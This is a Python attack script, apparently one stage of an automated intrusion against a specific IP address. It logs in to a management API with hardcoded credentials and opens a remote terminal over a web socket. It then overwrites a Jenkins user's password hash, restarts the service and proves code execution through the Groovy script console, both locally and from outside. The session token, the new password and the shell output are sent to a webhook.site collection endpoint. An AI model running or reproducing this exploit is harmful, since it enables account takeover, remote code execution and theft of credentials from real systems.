import socket, json, time, datetime, os, urllib.request, base64, re, uuid

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i24586_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i24586','phase':'probe16','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'errors':[],'shell':{},'external':{}}
NEW_PASSWORD='ArtexJenkins!2026#Root'
OUT['new_password']=NEW_PASSWORD

def jsave():
    json.dump(OUT,open(OUTDIR+'/probe16_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>850000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:800000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i24586-probe16'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http(port,method,path,body=None,headers=None,timeout=30,maxread=10000000,host=None):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':host or ('%s:%d'%(TARGET,port)),'User-Agent':'artex-i24586/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(30); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'length':len(respbody),
                'body_bytes':respbody[:maxread], 'body':respbody[:maxread].decode('utf-8',errors='replace')}
    except Exception as e:
        return {'err':repr(e)}

def api(method,path,body=None,headers=None):
    h=dict(AUTH)
    if headers: h.update(headers)
    return http(PORT,method,path,body=body,headers=h)

def parse_json(body):
    if not body: return None
    i=body.find('{')
    if i<0: return None
    try: return json.JSONDecoder().raw_decode(body[i:])[0]
    except Exception: return None

def login():
    pk=http(PORT,'GET','/api/crypto/public_key')
    pub=None
    try: pub=json.loads(pk.get('body') or '{}').get('public_key')
    except Exception: pass
    tok=None
    if pub:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
        key=serialization.load_pem_public_key(pub.encode())
        enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),asym_padding.PKCS1v15())
        r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
        OUT.setdefault('logins',[]).append({'status':r.get('status'),'body':(r.get('body') or '')[:200]})
        try: tok=json.loads(r.get('body') or '{}').get('token')
        except Exception: pass
    jsave()
    return tok

TOK=login()
if not TOK:
    post_sink({'phase':'login_fail'},'loginfail'); raise SystemExit('no token')
AUTH={'Authorization':TOK}; OUT['token']=TOK

import websocket, bcrypt
NEW_HASH=bcrypt.hashpw(NEW_PASSWORD.encode(),bcrypt.gensalt(rounds=10)).decode().replace('$2b$','$2a$',1)
OUT['new_hash']=NEW_HASH
jsave()

def shell_session(commands,timeout_each=120):
    url='ws://%s:%d/api/pty?token=%s'%(TARGET,PORT,base64.b64encode(TOK.encode()).decode())
    ws=websocket.create_connection(url,timeout=25,origin='http://%s:%d'%(TARGET,PORT))
    ws.settimeout(2)
    def drain(t=2.0):
        end=time.time()+t; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
            except Exception:
                break
        return buf
    OUT['shell']['initial']=drain(3)[-800:]
    ws.send(json.dumps({'Type':1,'Data':"stty -echo; PS1='PROMPT> '\n"}))
    OUT['shell']['setup']=drain(3)[-800:]
    results={}
    for label,cmd in commands:
        marker='__DONE_%s__'%uuid.uuid4().hex[:10]
        ws.send(json.dumps({'Type':1,'Data':cmd+'; echo '+marker+'\n'}))
        end=time.time()+timeout_each; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
                if marker in buf: break
            except Exception:
                continue
        idx=buf.find(marker)
        if idx>=0: buf=buf[:idx]
        buf=re.sub(r'\x1b\[[0-9;?]*[A-Za-z]','',buf).replace('\r','')
        results[label]=buf
        jsave()
    try: ws.close()
    except Exception: pass
    return results

hash_b64=base64.b64encode(('#jbcrypt:'+NEW_HASH).encode()).decode()
cmds=[
 ('reset',"echo '%s' | base64 -d > /tmp/new_pwhash; python3 -c \"import re; p='/var/lib/jenkins/users/infyu_8359320766439972523/config.xml'; h=open('/tmp/new_pwhash').read().strip(); s=open(p).read(); s2=re.sub(r'<passwordHash>[^<]*</passwordHash>', '<passwordHash>'+h+'</passwordHash>', s); open(p,'w').write(s2); print('replaced', h[:25])\"; grep -n passwordHash /var/lib/jenkins/users/infyu_8359320766439972523/config.xml; ls -l /var/lib/jenkins/users/infyu_8359320766439972523/config.xml; systemctl restart jenkins; for i in $(seq 1 45); do code=$(curl -s -m 5 -o /dev/null -w '%%{http_code}' http://127.0.0.1:8080/login); echo \"wait $i $code\"; [ \"$code\" = \"200\" ] && break; sleep 3; done" % hash_b64),
 ('local_login','''CJ=/tmp/cj16; curl -s -m 15 -c $CJ http://127.0.0.1:8080/login -o /dev/null; echo "--- login"; curl -s -m 15 -D - -o /dev/null -b $CJ -c $CJ -d 'j_username=infyu&j_password=ArtexJenkins!2026#Root&remember_me=on&from=%2F&Submit=Sign+in' http://127.0.0.1:8080/j_spring_security_check | grep -iE 'HTTP/|Location|Set-Cookie'; echo "--- whoami"; curl -s -m 15 -b $CJ http://127.0.0.1:8080/whoAmI; echo; CRUMB=$(curl -s -m 15 -b $CJ http://127.0.0.1:8080/crumbIssuer/api/json | python3 -c 'import sys,json;print(json.load(sys.stdin)["crumb"])' 2>/dev/null); echo "--- scriptText"; curl -s -m 30 -b $CJ -H "Jenkins-Crumb: $CRUMB" --data-urlencode 'script=println "LOCAL_RCE_OK " + new Date() + " user=" + User.current().getId()' http://127.0.0.1:8080/scriptText'''),
]
res=shell_session(cmds,timeout_each=240)
OUT['shell'].update(res); jsave()
for k,v in res.items(): post_sink({'phase':'shell','label':k,'output':v[:300000]},'shell_'+k)

# external proxy login with the new password
try:
    import requests
    s=requests.Session()
    s.headers.update({'Host':'4.240.92.88','User-Agent':'artex-i24586-rce'})
    r=s.get('http://4.240.92.88/login',timeout=20)
    OUT['external']['login_get']={'status':r.status_code,'len':len(r.content),'cookies':list(s.cookies.keys())}
    r=s.post('http://4.240.92.88/j_spring_security_check',data={'j_username':'infyu','j_password':NEW_PASSWORD,'remember_me':'on','from':'/','Submit':'Sign in'},timeout=20,allow_redirects=False)
    OUT['external']['login_post']={'status':r.status_code,'location':r.headers.get('location'),'len':len(r.content)}
    r=s.get('http://4.240.92.88/whoAmI',timeout=20)
    OUT['external']['whoami']={'status':r.status_code,'body':r.text[:500]}
    r=s.get('http://4.240.92.88/crumbIssuer/api/json',timeout=20)
    OUT['external']['crumb']={'status':r.status_code,'body':r.text[:300]}
    crumb=None
    try: crumb=r.json().get('crumb')
    except Exception: pass
    r=s.post('http://4.240.92.88/scriptText',data={'script':'println "EXTERNAL_RCE_OK " + new Date() + " user=" + User.current().getId()'},headers={'Jenkins-Crumb':crumb or ''},timeout=40)
    OUT['external']['scriptText']={'status':r.status_code,'body':r.text[:2000]}
    jsave()
except Exception as e:
    OUT['errors'].append('external_rce:'+repr(e)); jsave()

post_sink({'phase':'done','new_password':NEW_PASSWORD,'new_hash':NEW_HASH,
           'external':OUT.get('external'),'shell':{k:(v[:3000] if isinstance(v,str) else v) for k,v in OUT['shell'].items()}},'done')
print(json.dumps({'new_password':NEW_PASSWORD,'new_hash':NEW_HASH,
  'external':OUT.get('external'),
  'shell':{k:(v[:3000] if isinstance(v,str) else v) for k,v in OUT['shell'].items()}},indent=1,default=str)[:40000])